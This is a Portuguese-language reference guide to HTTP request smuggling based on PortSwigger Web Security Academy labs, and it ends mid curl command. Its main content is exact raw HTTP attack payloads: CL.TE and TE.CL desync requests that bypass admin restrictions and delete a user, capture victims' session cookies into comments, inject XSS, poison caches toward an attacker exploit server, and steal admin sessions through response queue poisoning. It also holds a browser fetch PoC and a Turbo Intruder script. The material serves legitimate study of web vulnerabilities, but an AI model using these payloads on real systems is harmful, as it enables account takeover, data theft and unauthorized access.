# HTTP Request Smuggling — Cobertura Completa
## Fonte: PortSwigger Web Security Academy

> Documento de referência para pesquisa de segurança ofensiva.  
> Cobre teoria completa + 17 labs com payloads RAW HTTP exatos.

---

## Sumário

1. [Teoria Fundamental](#1-teoria-fundamental)
2. [CL.TE — Content-Length frente, Transfer-Encoding atrás](#2-clte)
3. [TE.CL — Transfer-Encoding frente, Content-Length atrás](#3-tecl)
4. [TE.TE — Ofuscação do Header Transfer-Encoding](#4-tete)
5. [Detecção: Timing Attacks](#5-deteccao-timing-attacks)
6. [Detecção: Respostas Diferenciais](#6-deteccao-respostas-diferenciais)
7. [Exploração: Bypass de Controles de Segurança](#7-exploracao-bypass-de-controles)
8. [Exploração: Revelar Rewriting do Front-End](#8-exploracao-revelar-rewriting)
9. [Exploração: Capturar Requisições de Outros Usuários](#9-exploracao-capturar-requisicoes)
10. [Exploração: XSS Refletido](#10-exploracao-xss-refletido)
11. [Exploração: Open Redirect](#11-exploracao-open-redirect)
12. [Exploração: Web Cache Poisoning](#12-exploracao-web-cache-poisoning)
13. [Exploração: Web Cache Deception](#13-exploracao-web-cache-deception)
14. [HTTP/2 Request Smuggling — Teoria Avançada](#14-http2-request-smuggling-teoria)
15. [H2.CL — HTTP/2 com Content-Length injetado](#15-h2cl)
16. [H2.TE — HTTP/2 com Transfer-Encoding injetado](#16-h2te)
17. [CRLF Injection via HTTP/2](#17-crlf-injection-via-http2)
18. [Response Queue Poisoning](#18-response-queue-poisoning)
19. [Browser-Powered: CL.0 Request Smuggling](#19-cl0-request-smuggling)
20. [Browser-Powered: Client-Side Desync](#20-client-side-desync)
21. [Browser-Powered: Pause-Based Desync](#21-pause-based-desync)
22. [Labs — Soluções Detalhadas](#22-labs)
23. [Ferramentas e Mitigações](#23-ferramentas-e-mitigacoes)

---

## 1. Teoria Fundamental

### O que é HTTP Request Smuggling?

HTTP Request Smuggling é uma técnica para **interferir no processamento sequencial de requisições HTTP** em uma cadeia de servidores. Ocorre quando front-end e back-end discordam sobre onde uma requisição termina e a próxima começa.

### Arquitetura típica vulnerável

```
[Cliente] --> [Front-end / Proxy / CDN] --> [Back-end / Servidor de Aplicação]
                (Load Balancer, Nginx,          (Apache, Tomcat, Express, etc.)
                 CloudFront, HAProxy)
```

A vulnerabilidade existe porque múltiplas requisições HTTP são enviadas pela **mesma conexão TCP keep-alive**. O front-end encaminha o que acredita ser requisições completas ao back-end. Se os dois discordarem sobre os limites das requisições, o atacante pode "contrabandear" uma requisição parcial que se junta à próxima requisição legítima de outro usuário.

### Dois headers que definem o fim de uma requisição HTTP/1.1

**1. Content-Length (CL)**  
Indica o número exato de bytes no corpo da requisição:
```
POST /search HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

q=smuggling
```

**2. Transfer-Encoding: chunked (TE)**  
O corpo é enviado em "chunks" com tamanho hexadecimal precedendo cada bloco. O bloco `0` sinaliza o fim:
```
POST /search HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

b
q=smuggling
0

```

### Regra RFC 7230

Quando ambos os headers estiverem presentes, **Transfer-Encoding tem precedência** e Content-Length deve ser ignorado. O problema é que implementações reais frequentemente violam esta regra.

---

## 2. CL.TE

### Conceito

- **Front-end**: usa `Content-Length` para determinar o fim da requisição
- **Back-end**: usa `Transfer-Encoding: chunked`

O front-end encaminha exatamente N bytes (definido por Content-Length). O back-end processa o Transfer-Encoding e, quando chega ao chunk `0`, considera a requisição terminada — porém há bytes restantes no socket que se tornam o início da próxima requisição.

### Diagrama do ataque

```
Atacante envia:
POST / HTTP/1.1
Content-Length: 13          <-- front-end lê 13 bytes
Transfer-Encoding: chunked  <-- back-end usa isto

0\r\n                       <-- back-end para aqui (chunk zero = fim)
\r\n
SMUGGLED                    <-- estes bytes ficam no socket do back-end
```

O back-end vê a requisição terminar no `0`. Os bytes `SMUGGLED` ficam como "prefixo" da próxima requisição.

### Payload básico CL.TE

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

Enviando duas vezes, a segunda resposta será:  
`"Unrecognized method GPOST"`

*(O "G" foi prefixado ao "POST" da segunda requisição.)*

---

## 3. TE.CL

### Conceito

- **Front-end**: usa `Transfer-Encoding: chunked`
- **Back-end**: usa `Content-Length`

O front-end processa todos os chunks até o `0` e encaminha o corpo completo ao back-end. O back-end lê apenas `Content-Length` bytes e considera o restante como início de nova requisição.

### Diagrama do ataque

```
Atacante envia:
POST / HTTP/1.1
Content-Length: 3           <-- back-end lê apenas 3 bytes
Transfer-Encoding: chunked  <-- front-end usa isto

8\r\n                       <-- chunk de 8 bytes (hex)
SMUGGLED\r\n
0\r\n                       <-- front-end para aqui
\r\n
```

O back-end lê 3 bytes (`8\r\n`), ignora o restante. `SMUGGLED\r\n0\r\n\r\n` fica no socket.

### Payload básico TE.CL

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

> **Importante**: `5c` em hex = 92 bytes. Conte os bytes exatos do bloco smugglado.  
> A linha `0` deve ser seguida de `\r\n\r\n`.

Enviando duas vezes: segunda resposta retorna `"Unrecognized method GPOST"`.

---

## 4. TE.TE

### Conceito

Ambos os servidores suportam `Transfer-Encoding`, mas um pode ser induzido a **ignorar** o header através de ofuscação. Dependendo de qual servidor ignora, o comportamento resultante é equivalente a CL.TE ou TE.CL.

### Técnicas de ofuscação do header Transfer-Encoding

```http
Transfer-Encoding: xchunked

Transfer-Encoding : chunked

Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding:[tab]chunked

X: X[\n]Transfer-Encoding: chunked

Transfer-Encoding
 : chunked

Transfer-encoding: cow
```

### Payload TE.TE (usando header duplicado)

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

O front-end processa `Transfer-Encoding: chunked` normalmente.  
O back-end confunde-se com `Transfer-encoding: cow` e cai para `Content-Length: 4`.  
Resultado: equivalente a TE.CL.

---

## 5. Detecção: Timing Attacks

A detecção por timing explora o fato de que, se um servidor fica "esperando" por mais dados que nunca chegam, a resposta demora vários segundos.

### Detectar CL.TE via timing

Envie uma requisição onde o front-end encaminha apenas parte do corpo (segundo Content-Length), e o back-end fica aguardando o próximo chunk:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

- Front-end usa CL=4, encaminha `1\r\nA\r\n` (4 bytes) e para
- Back-end usa TE, recebeu chunk `1` (letra A), fica aguardando o próximo chunk
- **Resultado**: atraso de ~10 segundos antes da resposta → indica CL.TE

### Detectar TE.CL via timing

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

- Front-end usa TE, encaminha apenas o chunk `0` (considera completo), descarta `X`
- Back-end usa CL=6, recebeu apenas 3 bytes (`0\r\n`), aguarda mais 3 bytes
- **Resultado**: atraso → indica TE.CL

### Notas importantes sobre timing

- Testes de timing podem causar disrução a outros usuários
- Execute em aplicações de teste/staging sempre que possível
- Use `Connection: close` ou `Connection: keep-alive` conforme necessário
- Um atraso de 10+ segundos é sinal forte de vulnerabilidade

---

## 6. Detecção: Respostas Diferenciais

Após confirmação por timing, use respostas diferenciais para **confirmar sem ambiguidade**. Envie duas requisições em conexões **separadas**:

1. **Requisição de ataque** (contamina o buffer do back-end)
2. **Requisição normal** (deve receber resposta anômala se o ataque funcionou)

### Confirmar CL.TE via differential response

**Requisição 1 (ataque) — nova conexão:**
```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

**Requisição 2 (normal) — nova conexão:**
```http
GET / HTTP/1.1
Host: vulnerable-website.com
```

Se a segunda requisição receber **404**, o ataque funcionou: `GET /404 HTTP/1.1\r\nX-Ignore: X\r\n` foi prefixado à sua requisição normal.

### Confirmar TE.CL via differential response

**Requisição 1 (ataque) — nova conexão:**
```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1
0

```

**Requisição 2 (normal) — nova conexão:**
```http
GET / HTTP/1.1
Host: vulnerable-website.com
```

Segunda requisição recebe **404** → confirma TE.CL.

### Regras críticas para teste diferencial

- **NUNCA** envie as duas requisições pela mesma conexão TCP
- Envie a requisição normal imediatamente após o ataque
- Leve em conta balanceadores de carga (múltiplos back-ends)
- Em ambientes de produção, use horários de baixo tráfego

---

## 7. Exploração: Bypass de Controles de Segurança

### CL.TE — Acessar /admin via localhost

O front-end bloqueia `/admin` exceto para loopback. Smuggle uma requisição com `Host: localhost`:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

Envie duas vezes. A segunda resposta mostra o painel admin.

### CL.TE — Deletar usuário carlos

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 139
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

### TE.CL — Acessar /admin via localhost

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

71
POST /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

*`71` hex = 113 bytes. Recalcule para o seu payload exato.*

### TE.CL — Deletar carlos

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

### Bypass via header de autenticação SSL

Algumas aplicações validam certificados SSL no front-end e injetam headers como `X-SSL-CLIENT-CN`. Requisições smuggladas chegam ao back-end sem passar pela validação:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 64
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-SSL-CLIENT-CN: administrator
Foo: x
```

---

## 8. Exploração: Revelar Rewriting do Front-End

O front-end frequentemente adiciona headers extras às requisições (IP do cliente, protocolo, etc.). Para descobrir quais headers são adicionados:

### Técnica

1. Encontre um endpoint que **reflete parâmetros** na resposta (ex: função de busca)
2. Smuggle um POST para esse endpoint com o parâmetro reflectivo **ao final** do corpo
3. O corpo da requisição seguinte (que o back-end "cola" ao seu payload) conterá os headers injetados pelo front-end

### Payload para revelar headers (CL.TE)

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

A resposta da segunda requisição conterá algo como:

```
search=testPOST / HTTP/1.1
X-Forwarded-For: 1.2.3.4
X-Real-IP: 1.2.3.4
X-AbCdEf-Ip: 1.2.3.4       <-- header customizado revelado!
Host: vulnerable-website.com
...
```

### Usando o header revelado para acessar admin

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-AbCdEf-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

---

## 9. Exploração: Capturar Requisições de Outros Usuários

### Conceito

Smuggle um POST para um endpoint que armazena dados (comentários, perfil), com `Content-Length` inflado. O back-end aguarda mais bytes — que serão fornecidos pela próxima requisição de outra vítima. Os dados dessa vítima são armazenados no campo do atacante.

### Payload para capturar cookies (CL.TE)

Primeiro, reordene os parâmetros do POST de comentário para que `comment=` seja o **último** parâmetro:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 256
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=SUA-SESSAO-AQUI

csrf=SEU-CSRF-TOKEN&postId=5&name=Atacante&email=atacante@evil.com&website=&comment=
```

O `Content-Length: 400` no payload smugglado é maior que o corpo real. O back-end aguardará os bytes restantes, que virão da próxima requisição de uma vítima. Essa requisição (incluindo headers `Cookie:`) será armazenada no campo `comment`.

### Como recuperar

1. Envie o payload várias vezes (a vítima pode não aparecer imediatamente)
2. Navegue até o post de comentários
3. O comentário conterá a requisição HTTP completa da vítima, incluindo `Cookie: session=...`
4. Use o cookie roubado para autenticar como a vítima

### Ajuste fino do Content-Length

Se o cookie aparecer truncado, aumente gradualmente o `Content-Length`:

- Comece com 400 e vá aumentando (500, 600...) até capturar o cookie completo
- Valores muito altos podem causar timeout

---

## 10. Exploração: XSS Refletido

### Conceito

O request smuggling permite injetar XSS em **headers HTTP** que normalmente nunca chegam ao usuário vítima. O atacante smuggla uma requisição com um header malicioso (ex: `User-Agent`) que é refletido na resposta entregue à vítima.

### Payload CL.TE com XSS no User-Agent

A aplicação reflete o `User-Agent` em um campo oculto do formulário de comentários:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 150
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

### Como funciona

1. Front-end: vê uma requisição POST com CL=150 bytes
2. Back-end: processa TE, para no `0`, deixa o `GET /post?postId=5` no socket
3. Quando a vítima faz qualquer requisição, o back-end prepend o `GET` smugglado à dela
4. A vítima recebe a página `/post?postId=5` com `User-Agent` malicioso refletido no HTML
5. O `alert(1)` executa no contexto do site

### Vantagem sobre XSS clássico

Permite explorar reflexões em headers que o usuário/navegador nunca controla diretamente (como `User-Agent`, `X-Forwarded-For`, etc.), sem precisar que a vítima clique em um link malicioso.

---

## 11. Exploração: Open Redirect

Smuggle uma requisição com `Host` apontando para o servidor do atacante. O servidor legítimo emite um redirect para o Host injetado:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 54
Transfer-Encoding: chunked

0

GET /home HTTP/1.1
Host: attacker-website.com
Foo: X
```

A vítima recebe um `301/302` redirecionando para `attacker-website.com`.

---

## 12. Exploração: Web Cache Poisoning

### Conceito

Combine smuggling com cache para fazer com que respostas maliciosas sejam armazenadas em cache e entregues a múltiplos usuários.

### Payload CL.TE — Envenenar recurso JavaScript

**Etapa 1: Configurar exploit server**

Configure seu exploit server para servir em `/post`:
```javascript
alert(document.cookie)
```

**Etapa 2: Enviar payload de smuggling**

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 193
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: YOUR-EXPLOIT-SERVER.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

**Etapa 3: Verificar envenenamento do cache**

```http
GET /resources/js/tracking.js HTTP/1.1
Host: vulnerable-website.com
```

Se receber um redirect para seu exploit server → cache envenenado com sucesso.

### Mecanismo

1. O back-end processa a requisição smugglada `GET /post/next?postId=3` com seu Host
2. O servidor emite redirect `302` para `https://exploit-server.net/post`
3. O front-end associa esse redirect à URL `/resources/js/tracking.js` (próxima requisição na fila)
4. O cache armazena o redirect contra `/resources/js/tracking.js`
5. Qualquer usuário que carregue o tracking.js recebe o redirect → JavaScript malicioso executa

---

## 13. Exploração: Web Cache Deception

### Conceito

Ao contrário do cache poisoning (que injeta conteúdo malicioso), o cache deception faz o cache armazenar **dados sensíveis de um usuário autenticado** em uma URL que o atacante pode acessar.

### Payload CL.TE — Capturar API Key via cache

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Ignore: X
```

### Como funciona

1. Smuggle um `GET /my-account` — endpoint que mostra dados sensíveis do usuário logado
2. O header `X-Ignore: X` é o último header da requisição smugglada
3. Quando a vítima faz qualquer requisição, ela é "absorvida": `X-Ignore: XGET / HTTP/1.1`
4. Os headers da vítima (incluindo `Cookie: session=...`) fazem parte do smuggled request
5. O back-end processa `/my-account` com o cookie da vítima, retorna os dados dela
6. O front-end associa essa resposta a uma URL de recurso estático (ex: `/resources/js/tracking.js`)
7. O cache armazena os dados privados da vítima contra essa URL pública

### Recuperação dos dados

1. Envie o payload várias vezes
2. Abra janela anônima, carregue a página inicial
3. No Burp, busque pela string "Your API Key" em respostas de recursos estáticos
4. A API key da vítima estará no recurso em cache

---

## 14. HTTP/2 Request Smuggling — Teoria

### Por que HTTP/2 ainda é vulnerável?

HTTP/2 usa framing binário para delimitar requisições, eliminando a ambiguidade de CL vs TE. Porém, a vulnerabilidade surge quando:

**O front-end faz downgrade HTTP/2 → HTTP/1.1 para comunicar com o back-end**

Durante este downgrade, o front-end precisa converter a requisição HTTP/2 para HTTP/1.1. Se o front-end:
- Não valida o `content-length` injetado no HTTP/2
- Não remove o `transfer-encoding: chunked` injetado
- Não sanitiza valores de headers que contêm `\r\n`

...o atacante pode criar ambiguidade no HTTP/1.1 resultante.

### Tipos principais

| Tipo | Front-end | Back-end | Mecanismo |
|------|-----------|----------|-----------|
| H2.CL | HTTP/2 frames | Content-Length | Injeta CL: 0, corpo smugglado |
| H2.TE | HTTP/2 frames | Transfer-Encoding | Injeta TE: chunked |
| H2.0 | HTTP/2 frames | Ignora CL | Back-end ignora Content-Length |

### Injeção de headers em HTTP/2

Em HTTP/2, headers são binários. Para injetar `\r\n` em um valor de header via Burp Suite:

1. No Inspector, clique no header a editar
2. No campo valor, pressione **Shift + Enter** para inserir newline real
3. O Burp enviará como bytes binários — o front-end não filtra
4. No downgrade para HTTP/1.1, o `\r\n` vira delimitador de header

---

## 15. H2.CL

### Conceito

O front-end HTTP/2 aceita um header `content-length` injetado pelo atacante. Durante o downgrade para HTTP/1.1, usa esse valor como `Content-Length`. O back-end (usando CL) lê apenas N bytes, deixando o restante no socket.

### Payload H2.CL básico (via Burp Inspector)

```
:method: POST
:path: /
:authority: vulnerable-website.com
content-length: 0

GET /resources HTTP/1.1
Host: YOUR-EXPLOIT-SERVER.exploit-server.net
Content-Length: 5

x=1
```

*(Em Burp, configure o protocolo como HTTP/2 no painel Inspector → Request attributes)*

### Como funciona

1. Front-end recebe POST HTTP/2 com `content-length: 0`
2. No downgrade → `Content-Length: 0` no HTTP/1.1
3. Back-end lê 0 bytes de corpo, considera requisição completa
4. Bytes restantes (`GET /resources HTTP/1.1\r\nHost: exploit-server...`) ficam no socket
5. Próxima requisição de vítima é prefixada por esse GET malicioso
6. Vítima recebe redirect para exploit server carregando JS malicioso

### Exploração para XSS

Configure seu exploit server para servir `/resources` com:
```javascript
alert(document.cookie)
```

Envie o payload várias vezes esperando coincidir com o momento em que a vítima importa o JavaScript.

---

## 16. H2.TE

### Conceito

HTTP/2 proíbe `transfer-encoding: chunked` (incompatível com framing binário). Alguns front-ends não removem este header ao fazer downgrade. O back-end HTTP/1.1 o processa normalmente.

### Payload H2.TE básico

```
:method: POST
:path: /
:authority: vulnerable-website.com
transfer-encoding: chunked

0

SMUGGLED
```

*(Se o front-end não remover o TE, o back-end processa como chunked)*

### Teste de confirmação H2.TE

```
:method: POST
:path: /x
:authority: vulnerable-website.com
transfer-encoding: chunked

0

GET /x HTTP/1.1
Host: vulnerable-website.com

```

Se uma em cada duas requisições retornar 404, o smuggling está funcionando.

---

## 17. CRLF Injection via HTTP/2

### Conceito

Headers HTTP/2 são binários — `\r\n` dentro de um valor não é interpretado como delimitador. Quando o front-end faz downgrade para HTTP/1.1, insere `\r\n` literal entre headers. Se o atacante incluiu `\r\n` no valor de um header HTTP/2, o resultado no HTTP/1.1 terá headers extras injetados.

### Como injetar CRLF no Burp Suite

1. No Inspector do Burp, adicione um header personalizado
2. Nome: `foo`
3. Valor: pressione **Shift+Enter** para inserir newline real, então:
   ```
   bar
   Transfer-Encoding: chunked
   ```

O Burp envia o newline como bytes binários no frame HTTP/2. O front-end não filtra. No downgrade, vira:
```http
foo: bar\r\n
Transfer-Encoding: chunked\r\n
```

### Payload CRLF para capturar sessão (Lab 13)

Adicione header com CRLF injection via Inspector:
- Nome: `foo`
- Valor (com Shift+Enter entre linhas):
  ```
  bar
  Transfer-Encoding: chunked
  ```

Corpo da requisição:
```
0

POST / HTTP/1.1
Host: vulnerable-website.com
Cookie: session=SUA-SESSAO
Content-Length: 800

search=test
```

Após enviar e atualizar a página, o histórico de buscas da vítima conterá seus headers (incluindo Cookie).

---

## 18. Response Queue Poisoning

### Conceito

Diferente do smuggling convencional (que injeta um **prefixo** de requisição), o response queue poisoning smuggla uma **requisição completa e independente**.

Resultado: o front-end recebe **duas respostas** do back-end para o que ele pensou ser uma única requisição. A resposta extra fica na fila. A próxima requisição de qualquer usuário recebe a resposta da fila (que pode ser de outro usuário).

### Condições necessárias

1. O front-end reutiliza conexão TCP com o back-end (keep-alive)
2. Smuggling bem-sucedido de uma requisição **completa** (não apenas prefixo)
3. O back-end não fecha a conexão após processar

### Payload H2.TE para Response Queue Poisoning

```
:method: POST
:path: /x
:authority: vulnerable-website.com
transfer-encoding: chunked

0

GET /x HTTP/1.1
Host: vulnerable-website.com

```

*(O `\r\n\r\n` após o Host é essencial para completar a requisição smugglada)*

### Procedimento de ataque

1. Envie o payload → receba 404 (sua resposta normal para `/x`)
2. Aguarde ~5 segundos
3. Reenvie qualquer requisição → receba a resposta de **outro usuário** (ex: 302 de login do admin)
4. Extraia o cookie de sessão do header `Set-Cookie` da resposta capturada
5. Use o cookie para acessar `/admin` como administrador
6. Navegue para `/admin/delete?username=carlos`

### Exemplo de resposta capturada

```http
HTTP/1.1 302 Found
Location: /my-account
Set-Cookie: session=COOKIE-DO-ADMIN; Secure; HttpOnly; SameSite=None
```

Use esse cookie para autenticar como admin.

---

## 19. CL.0 Request Smuggling

### Conceito

Certos endpoints (geralmente para arquivos estáticos ou recursos que não esperam corpo) **ignoram o Content-Length** completamente, tratando qualquer requisição como se tivesse CL=0. O front-end usa o CL real; o back-end ignora — criando dessincronia.

### Identificação de endpoints vulneráveis

Endpoints candidatos:
- `/resources/images/blog.svg`
- `/resources/css/labs.css`
- Qualquer rota de arquivo estático que não processa corpo

### Teste com Burp (grupo de requisições)

1. No Repeater, crie dois tabs e agrupe-os
2. Tab 1 (ataque):

```http
POST /resources/images/blog.svg HTTP/1.1
Host: vulnerable-website.com
Cookie: session=SUA-SESSAO
Connection: keep-alive
Content-Length: 34

GET /hopefully404 HTTP/1.1
Foo: x
```

3. Tab 2 (normal):

```http
GET / HTTP/1.1
Host: vulnerable-website.com
```

4. Selecione "Send group in sequence (single connection)"
5. Se Tab 2 retornar 404 → endpoint vulnerável a CL.0

### Payload de exploração — Acessar admin e deletar carlos

```http
POST /resources/images/blog.svg HTTP/1.1
Host: vulnerable-website.com
Cookie: session=SUA-SESSAO
Connection: keep-alive
Content-Length: 52

GET /admin/delete?username=carlos HTTP/1.1
Foo: x
```

Tab 2 (requisição normal):
```http
GET / HTTP/1.1
Host: vulnerable-website.com
```

Envie em sequência na mesma conexão.

---

## 20. Client-Side Desync

### Conceito

Em vez de desincronizar front-end e back-end de servidor, o Client-Side Desync desincroniza o **navegador da vítima** com o servidor. Explora endpoints onde o servidor ignora o corpo (CL.0 no lado cliente), fazendo o navegador reter bytes no socket para a próxima requisição.

### Payload JavaScript (PoC para navegador)

```javascript
fetch('https://vulnerable-website.com/endpoint-vulneravel', {
    method: 'POST',
    body: 'POST /capturar HTTP/1.1\r\nHost: vulnerable-website.com\r\nContent-Length: 900\r\n\r\ncomment=',
    mode: 'cors',
    credentials: 'include'
}).catch(() => {
    fetch('https://vulnerable-website.com/', {
        mode: 'no-cors',
        credentials: 'include'
    });
});
```

A segunda fetch usa o socket "envenenado" pela primeira. A requisição da vítima é capturada no campo `comment`.

---

## 21. Pause-Based Desync

### Conceito

Alguns servidores respondem a requisições antes de receber o corpo completo — especialmente para rotas que não esperam corpo. Ao enviar os headers e pausar antes do corpo, o servidor responde. Os bytes do corpo ficam "pendurados" no socket e são interpretados como início da próxima requisição.

### Técnica com Turbo Intruder

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=100,
                           pipeline=False)
    
    attack = target.req.replace('Transfer-Encoding: chunked', 'Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n')
    engine.queue(attack, pauseMarker=['0\r\n\r\n'], pauseTime=61000)
    engine.queue(target.req)
```

---

## 22. Labs — Soluções Detalhadas

---

### Lab 1: HTTP request smuggling, basic CL.TE vulnerability
**Nível:** Practitioner  
**Objetivo:** Fazer o back-end processar uma requisição com método `GPOST`.

#### Configuração no Burp Suite
1. Burp Repeater → Inspector → Request attributes → protocolo: **HTTP/1**
2. Menu Repeater: deixe "Update Content-Length" **habilitado** (o CL aqui deve ser preciso)

#### Payload (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

#### O que acontece
- Front-end (usa CL=6): encaminha `0\r\n\r\nG` (6 bytes) ao back-end
- Back-end (usa TE): processa chunk `0` = fim da requisição; `G` fica no socket
- Segunda requisição: `GPOST / HTTP/1.1...` → back-end retorna **"Unrecognized method GPOST"**

#### Resultado esperado
Segunda resposta: `HTTP/1.1 403 Forbidden` com corpo `"Unrecognized method GPOST"`

---

### Lab 2: HTTP request smuggling, basic TE.CL vulnerability
**Nível:** Practitioner  
**Objetivo:** Fazer o back-end processar uma requisição com método `GPOST`.

#### Configuração no Burp Suite
1. Menu Repeater → **desmarque** "Update Content-Length"
2. Protocolo: HTTP/1

#### Payload (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

> **Nota:** `5c` hex = 92 bytes. Conte: `GPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\nx=1\r\n` = 92 bytes.  
> Após o `0` final, inclua `\r\n\r\n`.

#### O que acontece
- Front-end (usa TE): processa ambos os chunks (`5c` e `0`), encaminha tudo
- Back-end (usa CL=4): lê apenas `5c\r\n` (4 bytes), ignora o restante
- Restante (`GPOST / HTTP/1.1...0\r\n\r\n`) fica no socket do back-end
- Segunda requisição: prefixada por `GPOST...`

#### Resultado esperado
Segunda resposta: `"Unrecognized method GPOST"`

---

### Lab 3: HTTP request smuggling, obfuscating the TE header
**Nível:** Practitioner  
**Objetivo:** Fazer o back-end processar `GPOST` usando TE obfuscado (TE.TE → comportamento TE.CL).

#### Configuração no Burp Suite
- Desmarque "Update Content-Length"
- Protocolo: HTTP/1

#### Payload (enviar DUAS vezes)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

#### Variações de ofuscação para testar

```http
Transfer-Encoding: xchunked
```
```http
Transfer-Encoding : chunked
```
```http
Transfer-Encoding: chunked
Transfer-Encoding: x
```
```http
 Transfer-Encoding: chunked
```
*(espaço antes do header name)*

#### O que acontece
- Front-end processa `Transfer-Encoding: chunked` normalmente (encaminha tudo)
- Back-end encontra `Transfer-encoding: cow` inválido, ignora TE, usa CL=4
- Comportamento resultante: idêntico ao TE.CL

---

### Lab 4: HTTP request smuggling, confirming a CL.TE vulnerability via differential responses
**Nível:** Practitioner  
**Objetivo:** Confirmar CL.TE obtendo 404 em requisição normal.

#### Requisição 1 — Ataque (nova conexão)

```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

#### Requisição 2 — Normal (nova conexão, imediatamente após)

```http
GET / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```

#### Resultado esperado
Requisição 2 retorna **404** → vulnerabilidade CL.TE confirmada.

#### Automação com curl (duas conexões separadas)

```bash
# Requisição 1 (ataque)
curl -s -o /dev/null -w "%{http_code}" \
  --http1.1 \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Content-Length: 35" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\n\r\nGET /404 HTTP/1.1\r\nX-Ignore: X' \
  "https://SEU-LAB-ID.web-security-academy.net/"

